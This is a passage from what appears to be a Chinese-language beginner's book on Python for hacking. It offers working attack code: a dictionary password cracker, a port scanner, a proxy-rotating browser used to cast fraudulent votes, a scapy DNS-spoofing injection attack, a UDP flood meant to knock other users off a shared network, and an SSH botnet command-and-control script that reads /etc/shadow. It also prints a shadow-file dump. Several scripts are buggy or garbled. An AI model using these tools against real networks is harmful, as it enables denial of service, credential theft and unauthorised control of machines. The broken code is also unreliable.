Python 的库几乎是该编程语言中几乎所有元素的集合。这个庞大的集合包含多个内置模块，允许你访问系统中的不同功能。Python 标准库还负责提供对模块的访问，这些模块旨在增强 Python 固有的可移植性。这意味着在创建代码时，你可以摆脱平台限制。

如果你在 Windows 机器上运行 Python，那么你的安装中很可能已经包含了整个标准库。如果你使用 UNIX 或任何类似的操作系统，如果你想获取某些可选组件，可能需要使用操作系统中可用的打包工具。

到此为止，你已经掌握了 Python 的基础知识。在为黑客创建自己的代码或从库中导入模块时，你将能够发现更多功能并了解它们的用途。

既然你正在学习编程以进行黑客攻击，那么提升进度的最佳方法就是在创建可用于黑客攻击的工具的同时学习。这意味着是时候做一些令人兴奋的事情了！

## 第 7 章：为黑客攻击做准备

到此为止，你已经基本了解 Python 的工作原理以及使用这种编程语言创建程序的方式。现在，你已经准备好学习如何使用 Python 脚本来攻破网站、网络等。

学习如何进行黑客攻击需要能够设置合适的工作环境，以便开发自己的利用工具。由于你已经安装了 Python 及其随附的标准库，你基本上已经为黑客攻击做好了准备。你现在需要做的就是安装本书中将详细介绍的利用所需的其他工具和库。

### 安装第三方库

第三方库本质上是不随 Python 安装原生提供的库。要获取它们，你只需从目标来源下载它们，解压刚刚下载的包，然后切换到目标目录。

如你所料，在基于他人已创建的资源开发自己的工具时，第三方库非常有用。由于 Python 是一种高度协作的编程语言，你可以使用从 GitHub 或 Python 官网等网站来源找到的库，并将其纳入你的代码中。在那里

一旦进入目录，你就可以使用命令 python setup.py install 安装下载的包。查看以下示例以了解具体操作：

```
programmer:~# wget http://xael.org/norman/python/python-nmap/python-nmap-0.2.4.tar.gz
--2012-04-24 15:51:51-- http://xael.org/norman/python/python-nmap/
python-nmap-0.2.4.tar.gz
Resolving xael.org... 194.36.166.10
Connecting to xael.org|194.36.166.10|:80... connected.
HTTP request sent, awaiting response... 200 OK
Length: 29620 (29K) [application/x-gzip]
Saving to: `map.tar.gz'
100%[======================================>] 29,620 60.8K/s in 0.5s
2012-04-24 15:51:52 (60.8 KB/s) - `map.tar.gz' saved [29620/29620]
programmer:~# tar -xzf map.tar.gz
programmer:~# cd python-nmap-0.2.4
programmer:~# python setup.py install
running install
running build
running build_py
creating build
creating build/lib.linux-x86_64-2.6
creating build/lib.linux-x86_64-2.6/map
creating nmap/__init__.py -> build/lib.linux-x86_64-2.6/map
copying map/example.py -> build/lib.linux-x86_64-2.6/map
copying nmap/map.py -> build/lib.linux-x86_64-2.6/map
running install_lib
creating /usr/local/lib/python2.6/dist-packages/map
copying build/lib.linux-x86_64-2.6/map/__init__.py -> /usr/local/lib/
python2.6/dist-packages/map
copying build/lib.linux-x86_64-2.6/map/example.py -> /usr/local/lib/
python2.6/dist-packages/map
copying build/lib.linux-x86_64-2.6/map/map.py -> /usr/local/lib/
python2.6/dist-packages/map
running install_egg_info
Writing /usr/local/lib/python2.6/dist-packages/python_nmap-0.2.4.egg-info
```

刚刚发生的事情是，你成功安装了一个将允许你解析



通过下载python-nmap包获取nmap结果。

提示：如果你希望更快地建立开发环境，可能需要获取一份BackTrack Linux渗透发行版的副本，它基本上允许你访问用于取证、网络分析、渗透测试和无线攻击的工具。

### 你的第一个 Python 程序：一个密码破解器

Python的优势在于在创建自己的程序时可以使用的强大库。
这个Python程序不仅会教你如何破解密码，还会帮助你
学习如何在代码中嵌入库并获得想要的结果。

要编写这个密码破解器，你需要一个crypt()算法，它允许你对UNIX格式的密码进行哈希处理。当你启动Python解释器时，你会发现这个代码所需的crypt库实际上已经在标准库中了。现在，要计算UNIX密码的加密哈希值，你只需要调用函数crypt.crypt()，然后将密码和盐作为参数设置。代码应返回一个包含哈希密码的字符串。

具体做法如下：

```
Programmer$ python
>>> help('crypt')
Help on module crypt:
NAME
crypt
FILE
/System/Library/Frameworks/Python.framework/Versions/2.7/lib/
python2.7/lib-dynload/crypt.so
MODULE DOCS
http://docs.python.org/library/crypt
FUNCTIONS
crypt(...)
crypt(word, salt) -> string
word will usually be a user's password. salt is a 2-character string
which will be used to select one of 4096 variations of DES. The
characters in salt must be either '.', '/', or an alphanumeric
character. Returns the hashed password as a string, which will be
composed of characters from the same alphabet as the salt.
```

现在，你可以尝试使用函数crypt()对目标密码进行哈希处理。一旦你能够导入所需的库，就可以将参数盐"HX"和密码"egg"发送到该函数。运行代码后，你将得到一个包含字符串"HX9LLTdc/jjIDE"的哈希密码。输出应该如下所示：

```
programmer$ python
>>> import crypt
>>> crypt.crypt("egg", "HX")
'HX9LLTdc/jjIDE'
```

发生这种情况时，你可以简单地编写一个程序，遍历整个字典，尝试每个可能产生用作密码的单词的单词。

现在，你需要创建两个可用于即将编写的程序的函数，即testPass和main。main函数将打开包含加密密码的文件（即password.txt），然后读取密码文件中各行的所有内容。之后，它将把各行拆分为哈希密码及其对应的用户名。随后，main函数将调用testPass函数，使用字典来测试哈希密码。

testPass函数将以仍然加密的密码作为参数，并在耗尽字典中可用的单词或成功解密密码后返回。程序将如下所示：

```
import crypt
def testPass(cryptPass):
    salt = cryptPass[0:2]

    dictfile = open("dictionary.txt","r")
    for word in dictfile.readlines():
        word = word.strip("\n")
        cryptword = crypt.crypt(word,salt)
        if (cryptword == cryptPass):
            print "[+] Found Password: "+word+"\n"
            return
    print "[-] Password Not Found.\n"
    return

def main():
    passfile = open("passwords.txt")
    for Line in passfile.readlines():
        if "*" in line:
            user = line.split(":")[0]
            cryptPass = line.split(":")[1][1:].strip(" ")
            print "[*] Cracking Password For: "+user
            testPass(cryptPass)

if __name__ == "__main__":
    main()
```

运行此代码时，你将能够看到以下输出：

```
programmer$ python crack.py
[*] Cracking Password For: victim
[+] Found Password: egg
[*] Cracking Password For: root
[-] Password Not Found.
```

根据这些结果，你可以推断出用户名“victim”的密码就在你现有的字典中。然而，用户名“root”的密码是你的字典中不包含的单词。这意味着你试图攻击的系统中管理员的密码更为复杂，但可能包含在另一种类型的字典中。

到此，你现在可以为Python设置理想的黑客环境，并学习如何利用其他黑客的可用资源。既然你已经能够创建第一个黑客工具，是时候发现如何制作自己的黑客脚本了！

## 第 8 章：网络黑客

网络攻击是任何允许黑客危及网络安全的过程或策略。当你能够执行网络攻击时，可以使用用户的账户及其附带的权限，窃取或修改存储的数据，运行代码以损坏系统或数据，或阻止授权用户访问服务。

在本章中，你将学习如何使用一些第三方工具和可以用Python编写的代码来攻击网络。同时，你还将更好地了解黑客如何获取目标信息，并根据他们发现的漏洞发起攻击。

### 侦察：你攻击的开篇之势

黑客攻击系统始于侦察，即在发起任何网络攻击之前发现网络中的战略漏洞。你可以将此视为黑客对目标的研究——他们越了解想要攻击的网络，就能收集到越多关于最佳工具的想法，从而发起最有可能在未被目标用户发现的同时造成最大损害的攻击。

请注意，每个人都可能是黑客的目标，这意味着学习黑客如何进行侦察也就意味着能够保护你自己的系统。每当你连接到互联网并通过网络发送数据时，你都会留下黑客可以追溯到你的足迹。发生这种情况时，黑客可能希望研究你在网络上的活动，并发现你系统中的漏洞，这将使他们更容易渗透并窃取对他们有价值的数据。

在本节中，你将学习如何构建简单的脚本，以扫描目标的易受攻击的TCP端口。为了与这些开放端口进行交互，你还需要创建TCP套接字。

Python是允许你访问BSD套接字接口的现代编程语言之一。如果你对这个概念不熟悉，BSD套接字会为你提供一个接口，让你编写应用程序，以便在主机之间直接进行网络通信。通过一系列套接字API实用程序，你将能够在目标的TCP/IP套接字上进行连接、监听、创建、绑定或发送流量。

当你能够利用目标的TCP时会发生什么？如果你能知道与你想要攻击的服务相关联的IP地址和TCP端口，那么你就能更好地规划攻击。大多数时候，这些信息对组织中的系统管理员是可用的，而这些数据也是管理员需要对任何攻击者隐藏的内容。在对任何网络发起攻击之前，你首先需要获取这些信息。

### 制作你的端口扫描器

端口扫描是一种方法，用于评估目标计算机中哪些端口是开放的，以及该特定端口上运行什么类型的服务。由于计算机通过打开端口来发送和接收数据以与其他设备通信并执行功能，开放端口可能是黑客想要利用的漏洞。可以将开放端口视为类似于小偷面前的开着的窗户——这些开放端口为任何想要窃取数据或在计算机内部驻扎以长期利用其弱点的黑客提供了免费通道。

请注意，端口扫描本身并非非法活动——事实上，网络安全人员会扫描客户端计算机的端口，以了解其漏洞并应用所需的安全协议。然而，端口扫描也是任何黑客发现新受害者并找出黑客攻击其系统的最佳方式的手段。同时，重复的端口扫描还可能导致拒绝服务，这意味着合法用户可能无法使用a



特定网络服务由于端口耗尽了资源。

端口扫描器将允许你查看主机及其附加的服务。本节将使你能够编写自己的 TCP 端口扫描器程序，它能够对目标的 TCP 进行全连接扫描，以识别你未来可能想要利用的主机，同时使用内置的 socket 模块，进而让你访问 BSD socket 接口。

如你所料，套接字几乎支撑着所有涉及网络通信的事物。当你打开网页浏览器时，你的计算机会打开一个套接字以与 Web 服务器通信。当你在线与其他计算机通信，或通过 Wi-Fi 向打印机发送请求时，也会发生同样的情况。

请看一下你将要使用的一些套接字函数：

```
sock = socket.socket(socket_family, socket_type)
Syntax for creating a socket

sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
Creates a stream socket

AF_INET
Socket Family (here Address Family version 4 or IPv4)

SOCK_STREAM
Socket type TCP connections

SOCK_DGRAM
Socket type UDP connections

gethostbyname("host")
Translate a host name to IPv4 address format

socket.gethostbyname_ex("host")
Translate a host name to IPv4 address format, extended interface

socket.getfqdn("8.8.8.8")
Get the fqdn (fully qualified domain name)

socket.gethostname()
Returns the hostname of the machine.

socket.error
Exception handling
```

有了这些信息，你可以创建一个简单的端口扫描器，它允许你连接到能够定义的每个端口，这些端口对应特定的主机。打开你的文本编辑器，然后将以下代码保存为 portscanner.py：

```
#!/usr/bin/env python
import socket
import subprocess
import sys
from datetime import datetime

#### Clear the screen
subprocess.call(['clear'], shell=True)

#### Ask for input
remoteServer = raw_input("Enter a remote host to scan: ")
remoteServerIP = socket.gethostbyname(remoteServer)

#### Print a nice banner with information on which host we are about to scan
print "-" * 60
print "Please wait, scanning remote host", remoteServerIP
print "-" * 60

#### Check what time the scan started
t1 = datetime.now()

#### Using the range function to specify ports (here it will scans all ports between 1 and 1024)

#### We also put in some error handling for catching errors
try:
    for port in range(1,1025):
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        result = sock.connect_ex((remoteServerIP, port))
        if result == 0:
            print "Port {}: ".format(port)
            sock.close()

except KeyboardInterrupt:
    print "You pressed Ctrl+C"
    sys.exit()

except socket.gaierror:
    print 'Hostname could not be resolved. Exiting'
    sys.exit()

except socket.error:
    print "Couldn't connect to server"
    sys.exit()

#### Checking the time again
t2 = datetime.now()

#### Calculates the difference of time, to see how long it took to run the script
total = t2 - t1

#### Printing the information to screen
print 'Scanning Completed in: ', total
```

在解释器提示符下运行此程序时，输出应如下所示：

```
$ python portscanner.py

Enter a remote host to scan: www.your_host_example.com
--------------------------------------------------------------------------------
Please wait, scanning remote host xxxx.xxxx.xxxx.xxxx

Port 21:  Open
Port 22:  Open
Port 23:  Open
Port 80:  Open
Port 110: Open
Port 111: Open
Port 143: Open
Port 443: Open
Port 445: Open
Port 587: Open
Port 993: Open
Port 995: Open

Scanning Completed in: 0:06:34.705170
```

### 使用 Mechanize 库执行匿名侦察

大多数计算机用户使用网页浏览器来浏览网站并在互联网上查看内容。每个网站都有不同的功能，但通常会读取特定的文本文档，分析它，然后将其显示给用户，就像源文件与 Python 解释器交互的方式一样。

使用 Python，你可以通过获取和解析网站的 HTML 源代码来浏览互联网。这种编程语言自带不同的库可以处理 Web 内容，但对于这个技巧，你将使用 Mechanize，它包含名为 Browser 的主类。请看这个示例脚本，它将向你展示如何获取网站的源代码：

```
import mechanize

def viewPage(url):
    browser = mechanize.Browser()
    page = browser.open(url)
    source_code = page.read()
    print source_code

viewPage('http://www.syngress.com/')
```

运行此脚本时，你将看到 syngress.com 索引页面的 HTML 代码，它将如下所示：

```
recon:~# python viewPage.py
<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Transitional//EN"
"http://www.w3.org/TR/xhtml1/DTD/xhtml1-transitional.dtd">
<html xmlns="http://www.w3.org/1999/xhtml">
<head>
<title>
Syngress.com - Syngress is a premier publisher of content in
the Information Security field. We cover Digital Forensics, Hacking
and Penetration Testing, Certification, IT Security and Administration, and
more.
</title>
<meta name="description" content="" /> <meta name="keywords"
content="" />
.. <SNIPPED>..
```

#### 浏览时确保匿名性

既然你知道如何获取网页，你将想要创建一个脚本，允许你匿名从网站检索信息。如你所知，Web 服务器会记录查看其网站的不同用户的 IP 地址，以便识别他们。这通常可以通过使用 VPN（虚拟专用网络）或使用 Tor 来防止。当你使用 VPN 时，所有流量都会自动路由到专用网络。有了这个概念，你会明白可以使用 Python 连接到代理服务器，这将为你的程序增加一层匿名性。

你可以使用 Browser 类来指定特定程序将使用的代理服务器。对于此脚本，你可以使用 www.hidemyass.com 提供的 HTTP 代理。以防此代理不可用，你可以直接访问该网站并选择可用的 HTTP 代理。你也可以在 http://rmccurdy.com/scripts/proxy/good.txt 上为你的代码获取其他优秀的代理。

```
import mechanize
def testProxy(url, proxy):
    browser = mechanize.Browser()
    browser.set_proxies(proxy)
    page = browser.open(url)
    source_code = page.read()
    print source_code

url = 'http://ip.nefsc.noaa.gov/'
hideMeProxy = {'http': '216.155.139.115:3128'}
testProxy(url, hideMeProxy)
```

你将看到你试图访问的网站认为你正在使用 IP 地址 216.155.139.115，这实际上是你的代理为你提供的 IP 地址。现在，继续构建你的脚本：

```
recon:~# python proxyTest.py
<html><head><title>What's My IP Address?</title></head>
<!SNIPPED.>
<b>Your IP address is...</b></font><br><font size=+2 face=arial
color=red> 216.155.139.115</font><br><br><center> <font size=+2
face=arial color=White><b>Your hostname appears to be...</b><br/>
font<br><font size=+2 face=arial color=red> 216.155.139.115.
choopa.net</font></font><font color=white
<..SNIPPED.>
```

此时，你的浏览器已经包含一层匿名性。但是，网站确实使用名为 user-agent 的字符串来识别登录其网站的唯一用户。该字符串通常允许网站获取关于用户的有用信息，以提供定制的 HTML 代码，从而提供更好的用户体验。但是，恶意网站也可以利用该信息来利用目标用户正在使用的浏览器。例如，某些旅游网站使用特定的 user-agent 字符串来检测使用 Macbook 浏览的用户，然后向这些用户提供更昂贵的选项。

既然你使用的是 Mechanize，你可以像更改代理一样更改 user-agent 字符串。你可以利用 http://www.useragentstring.com/pages/useragentstring.php 上可用的 user-agent 字符串，用于你即将编写的下一个函数。现在，你将创建一个脚本，允许你将 user-agent 字符串更改为 Netscape 浏览器：



```python
import mechanize
def testUserAgent(url, userAgent):
    browser = mechanize.Browser()
    browser.addheaders = userAgent
    page = browser.open(url)
    source_code = page.read()
    print source_code

url1 = 'http://whatismyuseragent.dotdoh.com/'
userAgent = {'User-agent': 'Mozilla/5.0 (X11; U; +'
    'Linux 2.4.2-2 i586; en-US; mIB) Gecko/20010131 Netscape6/6.01'}
testUserAgent(url1, userAgent)
```

运行这段代码后，你将能够看到，可以使用伪造的用户代理字符串来浏览网页。你当前正在浏览的网站会认为你使用的是 Netscape 6.01 浏览器，而不是直接使用 Python 抓取页面。

```
recon:~# python userAgentTest.py
<html>
<head>

<title>Browser UserAgent Test</title>
<style type="text/css">
..SNIPPED..
<p><a href="http://www.dotdoh.com" target="_blank"><img src="logo.gif" alt="Logo" width="646" height="111" border="0"></a></p>
<p><h4>Your browser's UserAgent string is: <span class="style1">Mozilla/5.0 (X11; U; Linux 2.4.2-2 i586; en-US; mIB) Gecko/20010131 Netscape6/6.01</em></span></h4>
</p>
..SNIPPED..
```

接下来会发生的是，你将要访问的网站会尝试提供 Cookie，以便在你下次返回时，能够将你识别为回访者。为了防止这些网站识别你，当你执行希望保持匿名的操作时，需要确保清除浏览器中的所有 Cookie。Python 中另一个名为 Cookielib 的内置库，允许你使用多种容器类型来处理网站提供的 Cookie。对于本脚本，你将使用一种可以将 Cookie 保存到磁盘，然后打印会话期间收到的 Cookie 的容器类型：

```python
import mechanize
import cookielib
def printCookies(url):
    browser = mechanize.Browser()
    cookie_jar = cookielib.LWPCookieJar()
    browser.set_cookiejar(cookie_jar)
    page = browser.open(url)
    for cookie in cookie_jar:
        print cookie

url = 'http://www.syngress.com/'
printCookies(url)
```

运行此脚本后，你将看到用于浏览 Syngress 网站的会话 ID Cookie：

```
recon:~# python printCookies.py
<Cookie syngress_session=BAh7CT0oY3VydVudHkIiCHVzZDoJbGZfdCI9Og9zZYNz
a9WuX21k1TU1ZW
FmNlImlXT05TZ0xMzUxMzE2ODI1IMS1BYTA4ZDUxOSIKZmxhc2hJQzonQWN0aW9uX2J1
Q29udGludWVJXGJ0cmMi2c0G0ZsYXNoSGFzaHsABjoKQHVzZWR7AAY3CDI%3D--
f8074A145f6Gc0dcB8238bd8441b7a5a39F76c8 forwww.syngress.com/>
```

### 将你的匿名浏览器最终定型为 Python 类

到此为止，你已经了解想要在匿名浏览器中包含的所有功能，并且为了在未来将所有这些功能导入到你将要创建的所有文件中，你需要将其转换为一个类。这将允许你在未来使用浏览器对象简单地调用该类。这个脚本将帮助你完成此操作：

```python
import mechanize, cookielib, random
class anonBrowser(mechanize.Browser):
    def __init__(self, proxies = [], user_agents = []):
        mechanize.Browser.__init__(self)
        self.set_handle_robots(False)
        self.proxies = proxies
        self.user_agents = user_agents + ["Mozilla/4.0", \\
        'FireFox/6.01', "ExactSearch", "Nokia7110/1.0"]
        self.cookie_jar = cookielib.LWPCookieJar()
        self.set_cookiejar(self.cookie_jar)
        self.anonymize()
    def clear_cookies(self):
        self.cookie_jar = cookielib.LWPCookieJar()
        self.set_cookiejar(self.cookie_jar)
    def change_user_agent(self):
        index = random.randrange(0, len(self.user_agents))
        self.addheaders = [("User-agent", \\
        (self.user_agents[index]))]
    def change_proxy(self):
        if self.proxies:
            index = random.randrange(0, len(self.proxies))
            self.set_proxies({'http': self.proxies[index]})
    def change_proxy(self):
        if self.proxies:
            index = random.randrange(0, len(self.proxies))
            self.set_proxies({'http': self.proxies[index]})
    def anonymize(self, sleep = False):
        self.clear_cookies()
        self.change_user_agent()
        self.change_proxy()
        if sleep:
            time.sleep(60)
```

这个类现在包含了你浏览时可能想要使用的用户代理列表，以及代理服务器列表。它还包含了你之前创建的功能，你可以单独调用，也可以使用 anonymize 函数一次性全部调用。anonymize 函数还允许你选择等待 60 秒的选项，这将增加你发送请求的时间间隔。虽然这不会改变你提交给网站的任何信息，但这一步骤会降低你访问的网站识别出发送给它们的信息来自单一来源的可能性。你还会注意到，文件 anonBrowser.py 包含这个类，并且应该保存在包含将调用它的脚本的本地目录中。

现在，你可以编写一个脚本来使用刚才创建的类。在这个示例中，你将在网站 kittenwar.com 上为一场在线比赛投票，你需要根据小猫的可爱程度进行投票。由于网站上的投票将根据用户会话进行统计，你需要对网站进行独特访问，才能让你的投票被计入。使用这个脚本，你应该能够匿名访问目标网站五次，从而允许你使用同一台计算机投出五票：

```python
from anonBrowser import *
ab = anonBrowser(proxies=[],\
    user_agents=[('User-agent', 'superSecretBroswer')])
for attempt in range(1, 5):
    ab.anonymize()
    print '[*] Fetching page'
    response = ab.open('http://kittenwar.com')
    for cookie in ab.cookie_jar:
        print cookie
```

运行此脚本后，你将能够使用五个不同的独特会话来获取目标网页，这意味着你每次访问时都使用不同的 Cookie。

### 无线攻击：Dnspwn 攻击

此攻击是使用 airpwn 工具创建的，该工具是一个用于无线 802.11 数据包注入的框架。该工具旨在监听传入数据包，并在传入数据与配置文件中指定的模式匹配时，向接入点注入内容。对你的目标来说，你的 airpwn 看起来和表现得就像他试图通信的服务器一样。该工具最初是为针对 HTTP 而创建的，但也可以用于利用 DNS。

本质上，使用 dnspwn 攻击意味着诱骗你的目标访问一个恶意网页，该网页会通过下载在目标计算机上安装恶意软件，或者伪造特定网站以窃取目标的凭据。要执行此攻击，你的计算机需要安装 Backtrack 或 Kali Linux，以及一个无线网卡适配器。

执行以下步骤：

- 1. 设置你的无线监控

为了嗅探目标的无线活动，你需要将无线网卡适配器设置为监控模式。为此，从 Kali Linux 中启动 airmon-ng，然后输入以下命令。

```
root@bt:~# airmon-ng start wlan0
```

现在，你将能够在 demo_insecure（目标）网络中捕获数据。

一旦监控启动并运行，你就可以开始创建攻击代码了。

- 2. 创建你的代码。

你需要使用 scapy 模块来执行 dnspwn 攻击。为此，你需要嗅探所有目的端口为 53 的 UDP 数据包，然后将数据包发送到你稍后将要创建的 send_response 函数。

```
from scapy.all import *

sniff(prn=lambda x: send_response(x),
      lfilter=lambda x:x.haslayer(UDP) and x.dport == 53)
```

既然你已经有了 scapy 模块，我们现在可以创建一个函数，允许你构建所需信息的请求，然后进行响应注入。你可以通过处理以下各层来实现这一点：

- 802.11 帧 – 将“to-ds”切换为“from-ds”标志，这将使你发出的请求看起来像是来自接入点

- 802.11 帧 – 更改目标和源的 MAC 地址





- IP 层 – 更改目标和源的 IP 地址
- UDP 层 – 更改目标和源的端口
- DNS 层 – 设置“answer”标志，然后添加你伪造的答案。

scapy 模块通过移除许多你无需关心的细节，使整个过程变得简单。一旦 scapy 抽象掉了其他细节，你就可以使用以下代码：

```
def send_response(x):
    # Get the requested domain
    req_domain = x[DNS].qdname
    spoofed_ip = '192.168.2.1'
    # Let's build our response from a copy of the original packet
    response = x.copy()
    # We need to start by changing our response to be "from-ds", or
from the access point.
    response.FCfield = 2L
    # Switch the MAC addresses
    response.addr1, response.addr2 = x.addr2, x.addr1
    # Switch the IP addresses
    response.src, response.dst = x.dst, x.src
    # Switch the ports
    response.sport, response.dport = x.dport, x.sport
    # Set the DNS flags
    response[DNS].qr = 1L
    response[DNS].ra = 1L
    response[DNS].ancount = 1
```

此时，你已为攻击设置好所有标志。下一步是创建并添加 DNS 回答：

```
response[DNS].an = DNSRR(
    rrname = req_domain,
    type = 'A',
    rclass = 'IN',
    ttl = 900,
    rdata = spoofed_ip
)
```

最后，注入你伪造的响应：

```
sendp(response)
```

### 将用户踢出你的网络

这个黑客技巧可能正是你梦寐以求的解决方案，尤其是当你使用的网络中有许多其他用户时。如你所见，在通过网络和自身网络接口发送和接收数据方面存在一定限制。造成此限制的原因是你拥有的带宽数量，如果其他用户不占用带宽，你的连接速度就会越快。

当本应可供你使用的所有带宽都遭受 DoS（拒绝服务攻击）时，你实际上可以通过搜索和操纵远程主机的服务，向另一个用户发起 DoS 攻击。一旦找到该服务，你就可以让程序以不应有的方式运行，导致远程主机占用所有可用资源，然后使其离线。或者，你也可以发起 UDP 洪水攻击，方法是向目标远程主机的多个端口发送大量 UDP 数据包。这将导致主机忽略任何监听该主机的应用程序，然后回复一个表示 ICMP 目标不可达的数据包。

要做到这一点，你只需打开文本编辑器并输入以下代码：

```
import socket #imports needed libraries
import random
```

```
sock=socket.socket(socket.AF_INET,socket.SOCK_DGRAM) #Creates a socket
bytes=random._urandom(1024) #Creates packet
ip=raw_input("Target IP: ") #The IP we are attacking
port=input('Port: ') #Port we direct to attack
```

```
while 1: #Infinitely loops sending packets to the port until the program is exited.
sock.sendto(bytes,(ip,port))
print "Sent %s amount of packets to %s at port %s." % (sent,ip,port)
sent= sent + 1
```

将此代码保存为 udpflood.py，保存时选择所有文件类型。要运行代码，打开 IDLE 然后执行程序，它将提示你输入所需的所有其他信息。请注意，此黑客技巧仅针对一个端口，但如果你想利用所有其他可用的 65,535 个端口。

## 第 9 章：Web 黑客技巧

你可能在想如何绕过某些网站保护策略，以获取想要的文件、匿名浏览，或获取更多关于你想要渗透以发动大规模攻击的网站的信息。在本章中，你将学习如何使用一些用 Python 创建的程序在网站上执行黑客攻击。

### 创建 SSH 僵尸网络

既然你已了解如何创建端口扫描器，并且知道如何发现易受攻击的目标，现在可以继续利用其漏洞。实现此目的的一种方法是利用安全外壳协议（SSH）来获取客户端的登录凭据。

什么是僵尸网络？顾名思义，机器人（Bots）在几乎任何设备上自动化服务时都非常有用。另一方面，僵尸网络是一组通过网络连接在一起的机器人，允许系统管理员高效地在由服务器或局域网连接的整个用户系统上执行自动化任务。虽然僵尸网络本质上是轻松管理多台计算机的工具，但它们也可以用于非预期目的，例如创建 DoS 或 DDoS（分布式拒绝服务攻击），这可能导致网站在一个会话中多次加载，或在社交媒体网站上持续评论。

这里有一个程序，它将允许你使用另一个名为 Fabric 的流行 Python 库创建自己的僵尸网络，这将使你能够创建一个名为 C&C（命令和控制）的应用程序，以便通过安全外壳主机管理多个受感染的主机。

#### 创建 C&C

假设作为攻击者的你已经攻破 SSH 并已获得访问权限。假设主机凭据存储在具有以下格式的文件中：username@hostname:port password。

有了这些凭据后，你需要考虑要创建的函数。这可能意味着你需要运行状态检查以查看运行中的主机，创建交互式 shell 会话以与目标主机通信，并在选定的主机上执行命令。

首先，你需要导入 fabric.api 命名空间的每个成员：

```
from fabric.api import *
```

之后，你需要设置环境变量 env.passwords（将主机字符串与可用密码映射）和 env.hosts（管理主机主列表），以便管理你想要攻击的所有主机。一旦设置好这些，你就不需要为每个新连接输入每个密码。

```
for line in open('creds.txt','r').readlines():
    host, passw = line.split()
    env.hosts.append(host)
    env.passwords[host] = passw
```

完成此设置后，你现在可以继续运行命令。你可以使用以下函数：

- local(command) – 在目标本地系统上运行命令
- sudo(command) – 使用超级用户（或管理员）权限远程执行 shell 命令
- put(local_path, remote_path) – 远程上传文件
- open_shell() – 远程打开交互式 shell
- run(command) – 远程执行 shell 命令
- get(remote_path, local_path) – 远程下载文件

现在，你可以创建一个函数，允许你创建命令字符串并运行它。以下是创建 run_command 的代码：

```
def run_command(command):
    try:
        with hide("running", "stdout", "stderr"):
            if command.strip()[0:5] == "sudo":
                results = sudo(command)
            else:
                results = run(command)
    except:
        results = "Error"
    return results
```

现在，你可以创建一个任务，允许你使用 run_command 函数，通过执行名为 uptime 的命令来检查哪些主机处于活动状态：

```
def check_hosts():
    """ Checks each host to see if it's running """
    for host, result in execute(run_command, "uptime", hosts.env.hosts).iteritems():
        running_hosts[host] = result if result.succeeded else "Host Down"
```

要执行其他任务，你需要检查想要向其发送其他命令或创建 shell 会话的主机。为此，你需要创建一个菜单，使用 Fabric 的 execute 函数在指定主机上执行其他任务。代码的这部分应该如下所示：



```
1 def get_hosts():
2     selected_hosts = []
3     for host in raw_input("hosts (eg: 0 1): ").split():
4         selected_hosts.append(env.hosts[int(host)])
5     return selected_hosts
6
7 def menu():
8     for num, desc in enumerate(["List hosts", "Run command", "Open Shell", "Exit"]):
9         print "[" + str(num) + "] " + desc
10    choice = int(raw_input("\n" + PROMPT))
11    while (choice > 3):
12        list_hosts()
13        # If we choose to run a command
14        if choice == 1:
15            cmd = raw_input("Command: ")
16            # Execute the "run_command" task with the given command on the selected hosts
17            for host, result in execute(run_command, cmd, hosts=get_hosts()).iteritems():
18                print "[" + host + "]: " + cmd
19                print ("-" * 80) + "\n" + result + "\n"
20        # If we choose to open a shell
21        elif choice == 2:
22            host = int(raw_input("Host: "))
23            execute(open_shell, env.hosts[host])
24        for num, desc in enumerate(["List hosts", "Run Command", "Open Shell", "Exit"]):
25            print "[" + str(num) + "] " + desc
26        choice = int(raw_input("\n" + PROMPT))
27

28 if __name__ == "__main__":
29    fill_hosts()
30    check_hosts()
31    menu()
```

将代码另存为 fabfile.py，然后在解释器提示符下运行它。运行时的完整代码如下：

```
root:$2y$07$nGdScSs1tKqKUgP8FaLc8hf1Vlm09mGex.sd/gLu/hV6SAu/MZdeoYob808GPF55JzUeM5n5FQr2A:13779:0:99999:7:::
daemon:*:15775:0:99999:7:::
bin:*:15775:0:99999:7:::
sys:*:15775:0:99999:7:::
sync:*:15775:0:99999:7:::
games:*:15775:0:99999:7:::
man:*:15775:0:99999:7:::
lp:*:15775:0:99999:7:::
mail:*:15775:0:99999:7:::
news:*:15775:0:99999:7:::
uucp:*:15775:0:99999:7:::
proxy:*:15775:0:99999:7:::
www-data:*:15775:0:99999:7:::
backup:*:15775:0:99999:7:::
list:*:15775:0:99999:7:::
irc:*:15775:0:99999:7:::
gnats:*:15775:0:99999:7:::
nobody:*:15775:0:99999:7:::
systemd-network:*:15775:0:99999:7:::
systemd-resolve:*:15775:0:99999:7:::
messagebus:*:15775:0:99999:7:::
_apt:*:15775:0:99999:7:::
uuidd:*:15775:0:99999:7:::
dnsmasq:*:15775:0:99999:7:::
sshd:*:15775:0:99999:7:::
polkitd:*:15775:0:99999:7:::
saned:*:15775:0:99999:7:::
usbmux:*:15775:0:99999:7:::
rtkit:*:15775:0:99999:7:::
debian-tor:*:15775:0:99999:7:::
pulse:*:15775:0:99999:7:::
colord:*:15775:0:99999:7:::
geoclue:*:15775:0:99999:7:::
hplip:*:15775:0:99999:7:::

fabric -l

[1] List Hosts
[2] Run Command
[3] Open Shell
[4] Exit

Fabric - S 2

ID | Host | Status
0 | root@192.168.56.101:22 | 07/17/14 up 10:40, 2 users, load average: 0.05, 0.03, 0.05
1 | root@192.168.56.102:22 | 07/17/14 up 10:40, 2 users, load average: 0.05, 0.03, 0.05

Host: 1
[root@192.168.56.101:22] Executing task 'open_shell'
Last login: Wed Jul 9 07:17:44 2014 from 192.168.56.1
root@kali:~#
root@kali:~# logout
logout

[1] List Hosts
[2] Run Command
[3] Open Shell
[4] Exit

Fabric - S 3

CityPython fabfile.py
[root@192.168.56.101:22] Executing task 'run_command'
[root@192.168.56.102:22] Executing task 'run_command'

[1] List Hosts
[4] Exit

Fabric - S 1

ID | Host | Status
0 | root@192.168.56.101:22 | 07/17/14 up 10:40, 2 users, load average: 0.05, 0.03, 0.05
1 | root@192.168.56.102:22 | 07/17/14 up 10:40, 2 users, load average: 0.05, 0.03, 0.05

Command: sudo cat /etc/shadow
hosts (eg 0 | 1 | all)
[root@192.168.56.101:22] Executing task 'run_command'
[root@192.168.56.102:22] Executing task 'run_command'
[root@192.168.56.101:22] sudo cat /etc/shadow
[root@192.168.56.102:22] sudo cat /etc/shadow

